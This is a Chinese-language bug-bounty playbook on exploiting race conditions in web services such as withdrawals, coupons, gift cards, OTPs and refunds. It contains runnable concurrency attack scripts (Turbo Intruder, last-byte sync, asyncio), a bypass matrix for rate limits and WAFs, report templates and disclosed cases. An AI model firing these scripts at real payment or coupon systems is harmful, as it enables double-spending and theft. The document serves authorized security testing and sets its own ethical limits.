# 竞态条件 (Race Conditions)

> 视角：黑盒。目标是让服务端的 "check → act" 在并发下失效。
> 交叉引用：文件上传竞态见 `file-upload/12-race-download.md`；GraphQL 批量放大见 `graphql.md`；支付逻辑见 `logic-flaws/00-index.md`。

---

## 1. 一句话说清

程序默认"读余额 → 判断够不够 → 扣款"是原子的，但并发请求让三个步骤交错执行。

```
请求 A: 读 balance=100 ──┐
请求 B: 读 balance=100 ──┤  两个请求都认为余额够
请求 A: 扣 100 → 0       │
请求 B: 扣 100 → -100    ┘  钱被"凭空"提出
```

**SRC 价值**：优惠券 / 余额 / 限购双花 = P1（$500–$5k），金融、电商、出行、SaaS 试用期都能放大。这类漏洞不依赖版本、不依赖配置错误，**只要业务流程有"一次性"语义就可能有**，是低竞争高单价的方向。

**判定口径**：单个请求合法、重复执行也合法（幂等）→ 不是漏洞。必须证明"同一资源在并发下被消耗/发放了多次"。

---

## 2. 四类模型（先分类，再选武器）

| 类型 | 本质 | 典型接口 | 观测点 |
|---|---|---|---|
| **① 限额突破**（limit overrun） | 一次性资源被并发消费 N 次 | 优惠券、礼品卡、提现、投票、点赞、试用 | 券状态 / 余额 / 计数 |
| **② 隐藏多步**（hidden multi-step） | 多步流程中，步骤可被打乱或跳过 | 改邮箱、改手机、绑定支付、实名认证 | 流程状态机 / 最终绑定值 |
| **③ 部分构造**（partial construction） | 对象创建到字段初始化之间有空窗 | 注册、邀请、建单、上传 | 临时对象 / null 字段 / 默认权限 |
| **④ 时间敏感**（time-sensitive） | 校验与过期之间存在边界 | 验证码、重置 token、会话、签名 | 过期时间前后行为 |

再按端点数量细分：

```
单端点竞态   同一接口并发（提现、券核销）—— 最常见
多端点竞态   下单 + 支付 + 取消 交叉并发 —— 单价最高
跨服务竞态   网关 / 订单 / 账务不同服务，事务不共享
```

---

## 3. 高频场景与参数

| 场景 | 描述 | 关键参数 | 危害 |
|---|---|---|---|
| 余额超扣 | 100 元并发提现 N 次 | `amount` `withdraw` `transfer` | 凭空提现 |
| 优惠券双花 | 一码一次被并发核销 | `couponCode` `promoCode` `voucher` | 多倍折扣 |
| 礼品卡 / 储值 | 卡号余额并发消费 | `cardNo` `giftCard` `redeem` | 直接资损 |
| 限购抢单 | 限购 1 件被并发买 N 件 | `quantity` `skuId` `stock` | 黄牛 / 超卖 |
| 邀请奖励 | 同一次邀请并发领多次奖励 | `inviteCode` `referral` `claim` | 薅奖励 |
| 验证码重用 | 一次性 code 并发用多次 | `code` `otp` `smsCode` | 绕过验证 |
| 唯一约束 | 同名 / 同邮箱并发注册 | `email` `username` `phone` | 伪造身份 / 撞库前置 |
| 状态机跳跃 | 同订单并发"取消"+"发货" | `orderId` `status` `action` | 退款又收货 |
| 退款幂等 | 同一订单并发退款多次 | `orderId` `refundId` | 重复退款 |
| 支付回调 | 同一回调并发到达 | `tradeNo` `notifyId` | 重复加币 |
| 文件上传 | 上传 / 校验 / 删除不原子 | `file` `filename` | RCE / 覆盖 |
| 积分 / 签到 | 每日一次被并发领多次 | `points` `checkin` | 积分通胀 |
| 试用期 | 首月免费被并发开通多次 | `planId` `trial` | 免费续期 |

**参数频率排序**（黑盒优先试这些名字）：`amount` / `quantity` / `couponCode` / `inviteCode` / `code` / `token` / `balance` / `stock` / `orderId` / `status`。

---

## 4. 什么接口值得打（3 分钟筛选）

```
□ 响应里出现 "剩余次数 / 库存 / 余额 / 已领取 / 限购" 字样
□ 业务上天然"只能一次"：券核销、签到、领奖、投票、邀请、试用
□ 请求体里有 amount / quantity（可放大的数值）
□ 有 check-then-act 的痕迹：先 GET 校验接口，再 POST 提交
□ 流程分多步，且每步都能单独调用（改邮箱：发码 → 验证 → 提交）
□ 客户端做了防重（按钮置灰、loading），但接口可直放
□ 一次性 token 在响应里返回，但服务端"用后置灰"存在延迟
□ 接口有 Idempotency-Key，但服务端不校验或可用新 key 复用
□ 状态机字段可自由传（`status=cancelled` 与 `status=shipped` 同时发）
```

命中 3 条以上 → 直接进第 5 节选武器。

---

## 5. 并发武器库（按精度排序）

### 5.1 精度阶梯

```
① 串行单线程                  → 基线，证明"正常只成功一次"
② 多线程 / asyncio 并发        → 入门，受网络抖动影响，窗口 > 50ms 才稳
③ HTTP/1.1 last-byte sync     → 把每个请求的最后一个字节压到一起发
④ HTTP/2 single-packet attack → 20–30 个请求塞进同一个 TCP 包，精度最高
```

**为什么必须用 ③④**：普通多线程的请求到达时间差在毫秒到几十毫秒级，而业务的 check 与 act 之间往往只有**几毫秒**。不同步并发，你会发现"只有 1 个成功"，误判为无漏洞。

### 5.2 Burp Repeater（最省事）

```
Burp 2023.9+：
① 把 N 个请求放进同一个 tab group
② 全选 → 右键 → "Send group in parallel (single-packet attack)"
③ 对比响应：状态码 / 业务码 / 时间戳是否出现"多个成功"
```

优点：不用写代码，自动做 HTTP/2 单包；缺点：请求数受 tab 数量限制，批量复现不方便。

### 5.3 Turbo Intruder（单包模板）

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,   # 关键：单连接才能单包
                           engine=Engine.BURP2)       # 关键：HTTP/2
    for i in range(20):                               # 20 个足够，不要 1000
        engine.queue(target.req, gate='race1')
    engine.openGate('race1')                          # 同时放行

def handleResponse(req, interesting):
    table.add(req)
```

判定：`handleResponse` 里看**业务码**而不是 HTTP 码——很多系统并发成功也返回 200。

> 官方脚本 `race-single-packet-attack.py` 就是这个结构，直接改 `range()` 即可。

### 5.4 HTTP/1.1 last-byte sync（不支持 HTTP/2 时）

原理：先发 `headers + body` 除最后一个字节，让服务端进入"已收完但未结束"状态；再把所有请求的最后一字节同时发出。

```python
# 伪代码：N 个 socket 各自 sendall(req[:-1])，最后统一 sendall(req[-1:])
import socket, time

def build(req):  # 确保以 \r\n\r\n + body 结尾，预留最后 1 字节
    return req.encode()

socks = []
for _ in range(20):
    s = socket.create_connection((host, port))
    s.sendall(build(req)[:-1])
    socks.append(s)
time.sleep(0.1)          # 等所有包都到达服务端缓冲区
for s in socks:
    s.sendall(build(req)[-1:])
```

现成工具：

```
race-the-web    last-byte sync，配置 *.race 文件，适合 HTTP/1.1
Raceocat        Go 实现，支持 last-byte sync 批量复现
Turbo Intruder  用 gate 实现同样的"最后一字节同步"
```

### 5.5 Python asyncio + httpx（近似并发，够用）

```python
import asyncio, httpx

URL = "https://target/api/withdraw"
HDR = {"Authorization": "Bearer <自己的token>", "Content-Type": "application/json"}
BODY = {"amount": 100}

async def fire(client, barrier):
    await barrier.wait()                       # 本地对齐起跑
    return await client.post(URL, json=BODY, headers=HDR)

async def main():
    async with httpx.AsyncClient(http2=True, timeout=10) as c:
        barrier = asyncio.Event()
        tasks = [asyncio.create_task(fire(c, barrier)) for _ in range(20)]
        await asyncio.sleep(0.2)               # 让连接全部就绪
        barrier.set()
        rs = await asyncio.gather(*tasks)
        for r in rs:
            print(r.status_code, r.text[:200])

asyncio.run(main())
```

说明：httpx 不保证单包，但对窗口 > 20ms 的业务足够；**先预热连接**（先发一次正常请求），否则 TLS 握手会把并发打散。

### 5.6 校准流程（避免误判）

```
1. 串行发 1 次 → 记录成功响应（作为模板）
2. 串行发 2 次 → 第二次应失败（证明"一次性"语义存在）★ 这一步不能省
3. 并发发 2 个 → 若 2 个都成功，漏洞嫌疑成立
4. 并发发 10–20 个，重复 5 轮 → 统计成功率
5. 核对服务端账本（余额 / 券状态 / 订单数）→ 确认副作用真实发生
```

第 2 步失败（第二次也成功）说明接口本来就不幂等受限，不是竞态，直接放弃。

---

## 6. 分场景 PoC

### 6.1 余额 / 提现超扣

```python
import threading, requests

BASE = "https://target"
H = {"Authorization": "Bearer <自己的token>"}

def withdraw():
    requests.post(f"{BASE}/api/withdraw", json={"amount": 100}, headers=H, timeout=10)

threads = [threading.Thread(target=withdraw) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]

print(requests.get(f"{BASE}/api/balance", headers=H).json())
```

证据：攻击前 `balance=100`；20 并发后 `balance=-400`（4 笔成功）；`/api/transactions` 出现 4 条 `SUCCESS`。

### 6.2 优惠券 / 礼品卡双花

```python
def use_coupon():
    requests.post(f"{BASE}/api/order/create",
                  json={"skuId": "X", "couponCode": "SAVE50"}, headers=H)

threads = [threading.Thread(target=use_coupon) for _ in range(20)]
```

观测：`/api/coupons` 里该券 `usedCount` 从 0 变 5，但业务规则是 1；或生成 5 个折扣订单。

> 礼品卡场景更敏感：Starbucks 案例是"卡内余额并发消费导致余额翻倍"。**只在自己买的卡上测，不碰他人的卡号**。

### 6.3 限购 / 库存超卖

```
限购 1 件：并发 10 次 createOrder(quantity=1)
预期：1 个订单成功，9 个报"超出限购"
异常：2+ 个订单成功，或库存扣成负数
```

### 6.4 OTP / 验证码重用

```
① 正常流程拿一个 code（自己的手机号）
② 并发 10 次 verify(code=同一个)
③ 若 2 次以上返回"验证成功"（或都换到 token）→ 一次性失效
```

变体：验证码绑定会话不严，A 的 code 在 B 的会话里也能用（这是逻辑漏洞，不必并发）。

### 6.5 隐藏多步：改邮箱 / 改手机

正常流程：`发送验证码 → 校验验证码 → 提交新邮箱`。攻击点：

```
① 同时向"旧邮箱"和"新邮箱"发起验证，抢占流程状态
② 在"已验证"标记写入前，并发提交两个不同邮箱（部分构造）
③ 并发 确认旧邮箱 / 确认新邮箱，看最终绑定值是否为攻击者邮箱
```

判定：账号最终 `email` 变成攻击者控制的值，且受害者未确认 → 账号接管链。

### 6.6 注册唯一性 / 邀请奖励

```python
def register():
    requests.post(f"{BASE}/api/register",
                  json={"email": "hunter+race@test.com", "username": "raceX", "password": "x"})

# 并发 20 次
```

观测：数据库里出现 2 条同 email 记录（大小写 / `+` 别名 / Unicode 归一化差异也算）；或同一邀请码领到多次奖励。

### 6.7 退款 / 支付回调幂等

```
同一 orderId 并发 refund 5 次 → 到账 5 笔
同一 tradeNo 并发回调 5 次    → 余额加 5 次
```

支付回调尤其常见：回调验签通过后直接 `balance += amount`，没有唯一索引兜底。

### 6.8 部分构造（partial construction）

```
场景：注册时先 INSERT user，再异步写 role / token / tenant
攻击：在 INSERT 后、字段写入前，用该账号访问需要 role 的接口
表现：role 为 null 时鉴权逻辑走了 else 分支 → 默认管理员 / 越权
手法：注册请求发出后立刻（不等响应）用该账号登录并访问高权接口
```

### 6.9 多端点竞态（单价最高）

```
A: POST /cart/add        （占库存）
B: POST /order/pay       （扣款）
C: POST /order/cancel    （释放库存）

并发 A + C：库存释放了但商品还在购物车 → 超卖
并发 B + C：已支付订单被取消 → 钱货两空
并发 退款 + 取消：双重释放资金
```

这类需要先画出订单状态机，再挑"两个方向相反"的操作同时发。

### 6.10 跨协议放大

```
GraphQL 别名：单请求 N 次核销（见 graphql.md 3.8）
WebSocket：同一连接上并发多条 mutation
HTTP/2：单包 20–30 个请求，最精确
```

### 6.11 文件上传

"上传成功 → 安全扫描 → 不通过则删除" 之间的窗口可执行 webshell，完整脚本与 .htaccess 竞态见 `file-upload/12-race-download.md`。

---

## 7. 判定与量化（怎么证明不是偶然）

### 7.1 三组对照（报告必附）

| 组 | 请求方式 | 预期（无漏洞） | 实测 |
|---|---|---|---|
| 基线 | 串行 1 次 | 1 成功 | 1 成功 |
| 对照 | 串行 2 次 | 1 成功 1 失败 | 1 成功 1 失败 |
| 攻击 | 并发 20 次 | 1 成功 | **4 成功** |

### 7.2 复现率

```
跑 5 轮，每轮 20 并发：
第 1 轮 4 成功 / 第 2 轮 5 / 第 3 轮 3 / 第 4 轮 4 / 第 5 轮 4
→ 平均 4 次/轮，成功率 20%（相对请求数），每轮稳定复现
```

只跑 1 轮、只成功 1 次就提交，容易被判"偶发 / 重放"。

### 7.3 服务端账本核对（最关键）

```
攻击前：GET /api/balance        → 100.00
        GET /api/coupons        → [{code:"SAVE50", used:false}]
攻击后：GET /api/balance        → -400.00
        GET /api/coupons        → [{code:"SAVE50", used:true, usedCount:4}]
        GET /api/orders?coupon=SAVE50 → 4 条折扣订单
        GET /api/transactions   → 4 条 SUCCESS，时间戳相差 < 30ms
```

时间戳高度集中 = 并发证据；**不要只贴响应码**。

### 7.4 CVSS

```
余额超扣 / 重复提现（金融）        = 8.1–9.1 Critical
礼品卡 / 储值双花                  = 7.5–8.1 High
优惠券双花                        = 6.5–7.5 Medium/High
限购绕过 / 超卖                    = 5.3–6.5 Medium
唯一约束破坏 → 身份伪造            = 7.5–8.1 High
验证码重用 → 绕过验证              = 7.5 High
多端点（退款 + 取消）双重获利      = 8.1–9.1 Critical
文件上传竞态 → RCE                 = 9.0+ Critical
```

### 7.5 影响段模板

```
接口 POST /api/withdraw 的余额校验与扣减非原子：服务端先读取余额判断是否充足，
再执行扣减，两步之间无行锁 / 分布式锁。使用 20 个并发请求（HTTP/2 单包）测试，
账户初始余额 100 元，单轮平均 4 笔提现成功，余额变为 -300 元，
交易流水中出现 4 条时间戳相差 12ms 的 SUCCESS 记录。5 轮复现，成功率稳定。
经济影响：1 元初始余额可放大为 4–5 元提现额度，可脚本化重复利用。
建议：扣减使用带条件的原子更新（UPDATE ... WHERE balance >= ?），
或对账户维度加分布式锁；提现流水增加唯一业务号并做幂等。

测试使用本人账号，测试完成后已联系平台风控退还全部超额提现（附沟通记录）。
```

---

## 8. Bypass 矩阵

| 拦截 | 绕法 |
|---|---|
| 单连接串行化 | HTTP/2 多路复用；或多 TCP 连接各自建连后 last-byte sync |
| 每 IP 限频 | 代理池 / 多出口 IP；降低请求数但提高同步精度（20 个足够） |
| 应用层限流（同账号） | 多账号同时打同一资源（券 / 库存），各自单请求 |
| Idempotency-Key | 不带该头；或每次换 key 但业务参数相同；或并发复用同一个 key 看服务端是否只认第一条 |
| 数据库唯一索引 | 大小写变体 `A@x` / `a@x`；`+` 别名；Unicode 归一化（全角 / 零宽字符）；前后空格 |
| 行锁 / `SELECT FOR UPDATE` | 缩小窗口：去掉不必要字段、用最小 body；改打"锁外"的关联表（订单明细 / 积分流水） |
| token 用后立即标记 | 在事务提交前并发（标记与业务写入不在同一事务时窗口更大） |
| 验证码 60s 有效 | 时间敏感竞态：在过期前 1–2 秒并发提交 |
| 客户端按钮置灰 / loading | 直接重放原始请求，客户端限制一律无效 |
| WAF 并发特征 | 降并发数、拉长间隔、改用多端点交叉（不同 URL 不触发同规则） |
| 分布式锁只锁用户 ID | 换资源维度：同一券码用不同账号并发核销 |

---

## 9. 利用提权 / 横向

```
余额 / 提现超扣          → 直接资损，可放大到账户维度
券 / 礼品卡双花          → 低价囤货、套现
限购绕过                 → 黄牛、刷单
唯一约束破坏             → 注册同名 admin / 伪造官方账号 → 钓鱼
验证码重用               → 绕过手机验证 → 批量注册 / 账号接管前置
改邮箱 / 改手机竞态      → 账号接管
多端点（支付 + 取消）    → 钱货两空 / 双重退款
文件上传竞态             → webshell → RCE
```

升级路径：

```
单券双花 → 证明可脚本化 → 估算单账号日收益 → 乘账号数 = 业务影响
越权 + 竞态 → 先拿别人资源，再并发消耗 → 危害叠加
```

---

## 10. 真实案例

- **Starbucks 礼品卡**：卡内余额并发消费，1000 美元余额被放大到 6000 美元。
- **Shopify**：合作伙伴邮箱确认竞态，可接管任意店铺（H1 #300305，$15,250）。
- **Cosmos faucet**：领币接口竞态，同一地址重复领取（H1 #1438052，$5,000）。
- **Tools for Humanity**：验证次数上限未同步，并发绕过（H1 #2110030，$3,000）。
- **Rust `std::fs::remove_dir_all`**：TOCTOU，符号链接替换导致任意目录删除（CVE-2022-21658）。
- **libcurl HTTP/2 连接复用**：TOCTOU 导致证书校验绕过（H1 #3335085）。
- 国内外卖 / 生鲜平台：优惠券双花、限购绕过，常见于大促前。

案例细节与原文链接见文末表格。

---

## 11. 复现 / 证据要点

### 11.1 报告必备

```
□ 攻击脚本（Python / Turbo Intruder / race-the-web 配置）
□ 基线对照：串行 1 次成功、串行 2 次第二次失败
□ 攻击结果：并发响应列表（状态码 + 业务码 + 时间戳）
□ 服务端账本：攻击前 / 攻击后的余额、券状态、订单数、流水
□ 复现率：5 轮 × 20 并发，每轮成功数
□ 影响估算：单账号可放大倍数 × 可注册账号数
□ 停手说明：已退还 / 已作废测试产生的异常数据，附沟通记录
```

### 11.2 PoC 模板

```
# 1) 攻击前
GET /api/balance        → {"balance":"100.00"}
GET /api/coupons        → [{"code":"SAVE50","used":false}]

# 2) 对照（串行）
POST /api/withdraw(100) → 200 SUCCESS
POST /api/withdraw(100) → 400 INSUFFICIENT_BALANCE     ← 证明一次性语义

# 3) 攻击（并发，脚本 attack.py，HTTP/2 单包 20 请求）
$ python3 attack.py
sent 20 concurrent withdraw(100)
responses: 4×200 SUCCESS, 16×400 INSUFFICIENT_BALANCE
timestamps: 12:00:01.120 ~ 12:00:01.132（跨度 12ms）

# 4) 攻击后
GET /api/balance        → {"balance":"-300.00"}
GET /api/transactions   → 4 条 SUCCESS，每笔 100

# 5) 复现
5 轮 × 20 并发，成功数 4/5/3/4/4，稳定复现
```

### 11.3 证据纪律

```
- 所有请求带自己的测试账号标识（X-Bug-Bounty 头 / 独立账号）
- 截图包含时间戳与账号 ID，证明"前后"是同一账号
- 响应里如含他人 PII，只留前 2 后 2
- 金额类漏洞：只做"最低可证明额度"，不要刷到天文数字
```

---

## 12. 不要做的事

- **禁**：真提现真金白银。只在自己的账号、平台允许的沙箱 / demo 环境操作；只能打生产时，**先联系平台**报备并发测试与退还机制。
- **禁**：用并发消耗**他人**的券 / 余额 / 库存 / 邀请奖励，哪怕技术上可行。
- **限**：单次并发 **20–30**（单包上限），绝不 1000+；那不是竞态测试，是 DoS。
- **限**：同一漏洞复现 5–10 轮即停，不刷上千次。
- **禁**：为扩大影响去批量注册账号刷券；证明"可脚本化"用 2–3 个账号演示即可。
- **禁**：在支付 / 清算链路上做"多端点同时取消 + 退款"的完整闭环，除非平台明确授权；证明单点即可。
- **报告里**：明确写出"测试产生的异常余额 / 订单已退还或作废"，并附截图，否则容易被判"未授权获利"。

## H1 真实案例

_共 5 份 HackerOne 已披露 High/Critical 报告命中本类，按 (赏金 + 投票×100) 排序取 Top 12_

| Severity | $ | 程序 | 标题（点击看原报告） | 摘要 |
|---|--:|---|---|---|
| Critical | 15250 usd | Shopify | [Ability to bypass partner email confirmation to take over any store given an employee email](https://hackerone.com/reports/300305) | I told Pete I would take a look at Spotify, hi Pete. Summary** It's possible to take over any store account through partners gi… |
| High | 3000 usd | Tools for Humanity | [Race Condition Enables Bypassing Verification Check](https://hackerone.com/reports/2110030) | Race Condition Enables Bypassing Verification Check |
| Critical | 5000 usd | Cosmos | [Race condition in faucet when using starport](https://hackerone.com/reports/1438052) | Hi team, I and Aditya sent this bug over email on Wed, 29 Dec, 17:45 IST |
| High | 4000 usd | Internet Bug Bounty | [Time-of-check to time-of-use vulnerability in the std::fs::remove_dir_all() function of the Rust …](https://hackerone.com/reports/1520931) | The implementation of `std::fs::remove_dir_all()` in the Rust standard library is vulnerable to a time-of-check to time-of-use … |
| High | — | curl | [TOCTOU Race Condition in HTTP/2 Connection Reuse Leads to Certificate Validation Bypass](https://hackerone.com/reports/3335085) | I've discovered a Time-of-Check to Time-of-Use (TOCTOU) vulnerability in how `libcurl` handles persistent HTTP/2 connections |

**命中本类的 weakness 分布：**

- Time-of-check Time-of-use (TOCTOU) Race Condition：3 条
- Concurrent Execution using Shared Resource with Improper Synchronization ('Race Condition')：1 条
- Uncategorized → 手工归类：1 条
